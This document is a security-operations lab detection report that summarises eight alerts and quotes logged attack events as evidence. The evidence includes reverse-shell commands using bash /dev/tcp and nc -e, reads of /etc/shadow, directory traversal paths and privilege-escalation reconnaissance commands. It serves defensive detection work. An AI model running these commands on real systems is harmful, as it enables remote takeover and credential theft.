# SOC lab detection report

Events analysed: 136  |  Alerts: 8

| Severity | Count |
| --- | --- |
| CRITICAL | 1 |
| HIGH | 3 |
| MEDIUM | 3 |
| LOW | 1 |

| MITRE technique | Alerts |
| --- | --- |
| T1003 | 1 |
| T1041 | 1 |
| T1059 | 1 |
| T1078 | 1 |
| T1110 | 1 |
| T1190 | 1 |
| T1548 | 1 |
| T1595 | 1 |

## Alerts

| Rule | Level | Severity | MITRE | Source | Count | Window |
| --- | --- | --- | --- | --- | --- | --- |
| 100104 Reverse shell command submitted | 13 | critical | T1059 | 127.0.0.1 | 4 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |
| 100101 Successful login after a burst of failures | 12 | high | T1078 | 127.0.0.1 | 4 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |
| 100106 Credential store read attempt | 12 | high | T1003 | 127.0.0.1 | 2 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |
| 100107 Large upload, possible data exfiltration | 11 | high | T1041 | 127.0.0.1 | 6 | 2026-12-30T18:18:49 -> 2026-12-30T18:19:23 |
| 100100 Repeated failed logins from one source | 10 | medium | T1110 | 127.0.0.1 | 66 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |
| 100103 Directory traversal attempt | 10 | medium | T1190 | 127.0.0.1 | 4 | 2026-12-30T18:19:04 -> 2026-12-30T18:19:22 |
| 100105 Privilege escalation reconnaissance | 9 | medium | T1548 | 127.0.0.1 | 8 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |
| 100102 Web content scanning | 8 | low | T1595 | 127.0.0.1 | 33 | 2026-12-30T18:18:48 -> 2026-12-30T18:19:22 |

## Evidence

### 100104 Reverse shell command submitted

A command that opens an interactive shell back to a remote host.

- `2026-12-30T18:18:48 shell_command /shell cmd=bash -i >& /dev/tcp/127.0.0.1/4444 0>&1`
- `2026-12-30T18:18:48 shell_command /shell cmd=nc -e /bin/sh 127.0.0.1 4444`
- `2026-12-30T18:19:22 shell_command /shell cmd=bash -i >& /dev/tcp/127.0.0.1/4444 0>&1`
- `2026-12-30T18:19:22 shell_command /shell cmd=nc -e /bin/sh 127.0.0.1 4444`

### 100101 Successful login after a burst of failures

A valid session started from a source that had just been failing authentication, the signature of a successful password guess.

- `2026-12-30T18:18:48 login_attempt /login user=admin success=True`
- `2026-12-30T18:18:48 login_attempt /login user=root success=True`
- `2026-12-30T18:19:22 login_attempt /login user=admin success=True`
- `2026-12-30T18:19:22 login_attempt /login user=root success=True`

### 100106 Credential store read attempt

An attempt to read a file that stores credentials.

- `2026-12-30T18:18:48 shell_command /shell cmd=cat /etc/shadow`
- `2026-12-30T18:19:22 shell_command /shell cmd=cat /etc/shadow`

### 100107 Large upload, possible data exfiltration

An upload larger than one megabyte from a client that is not a known backup agent.

- `2026-12-30T18:18:49 upload /upload bytes=4194304`
- `2026-12-30T18:18:49 upload /upload bytes=4194304`
- `2026-12-30T18:18:49 upload /upload bytes=4194304`
- `2026-12-30T18:19:22 upload /upload bytes=4194304`
- `2026-12-30T18:19:23 upload /upload bytes=4194304`

### 100100 Repeated failed logins from one source

Five or more failed authentication attempts from the same source inside the window.

- `2026-12-30T18:18:48 login_attempt /login user=admin success=False`
- `2026-12-30T18:18:48 login_attempt /login user=admin success=False`
- `2026-12-30T18:18:48 login_attempt /login user=admin success=False`
- `2026-12-30T18:18:48 login_attempt /login user=admin success=False`
- `2026-12-30T18:18:48 login_attempt /login user=admin success=False`

### 100103 Directory traversal attempt

A request path that walks up the directory tree to reach files outside the web root.

- `2026-12-30T18:19:04 http_request /../../etc/passwd`
- `2026-12-30T18:19:04 http_request /static/../../../../etc/shadow`
- `2026-12-30T18:19:22 http_request /../../etc/passwd`
- `2026-12-30T18:19:22 http_request /static/../../../../etc/shadow`

### 100105 Privilege escalation reconnaissance

Commands that enumerate sudo rights, setuid binaries, cron entries or the shadow file.

- `2026-12-30T18:18:48 shell_command /shell cmd=sudo -l`
- `2026-12-30T18:18:48 shell_command /shell cmd=find / -perm -4000 -type f 2>/dev/null`
- `2026-12-30T18:18:48 shell_command /shell cmd=cat /etc/shadow`
- `2026-12-30T18:18:48 shell_command /shell cmd=crontab -l`
- `2026-12-30T18:19:22 shell_command /shell cmd=sudo -l`

### 100102 Web content scanning

A sequence of requests for administrative, backup and debug paths, the fingerprint of an automated scanner.

- `2026-12-30T18:18:48 http_request /admin`
- `2026-12-30T18:18:48 http_request /phpmyadmin`
- `2026-12-30T18:18:48 http_request /.env`
- `2026-12-30T18:18:48 http_request /wp-login.php`
- `2026-12-30T18:18:48 http_request /server-status`
